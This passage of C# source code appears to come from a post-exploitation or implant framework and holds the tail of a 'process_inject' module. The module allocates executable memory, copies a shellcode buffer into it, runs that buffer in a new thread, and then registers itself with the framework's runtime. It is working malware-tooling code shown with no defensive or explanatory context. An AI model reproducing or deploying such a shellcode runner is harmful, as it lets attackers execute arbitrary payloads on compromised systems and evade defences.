                    mem = VirtualAlloc(IntPtr.Zero, new UIntPtr((uint)sc.Length), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                    if (mem == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_ALLOC", "VirtualAlloc failed errcode:" + Marshal.GetLastWin32Error());
                    Marshal.Copy(sc, 0, mem, sc.Length);
                    FlushInstructionCache(GetCurrentProcess(), mem, new UIntPtr((uint)sc.Length));
                    th = CreateThread(IntPtr.Zero, UIntPtr.Zero, mem, IntPtr.Zero, 0, out tid);
                    if (th == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_THREAD", "CreateThread failed errcode:" + Marshal.GetLastWin32Error());
                    if (waitMs > 0) WaitForSingleObject(th, (uint)waitMs);
                    o["method"] = "create_thread";
                    o["tid"] = tid;
                    o["baseAddress"] = "0x" + mem.ToInt64().ToString("x");
                }
                o["success"] = true;
                o["module"] = "process_inject";
                o["mode"] = mode;
                o["operation"] = "inline_scrunner";
                o["scSize"] = sc.Length;
                o["shellcodeSize"] = sc.Length;
                o["waitMs"] = waitMs;
                return o;
            }
            finally
            {
                // Do not free mem/section while a thread may still be running.
                CloseQuiet(hTimer);
                CloseQuiet(th);
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("process_inject", new ProcessInjectModule());
        }
    }
}
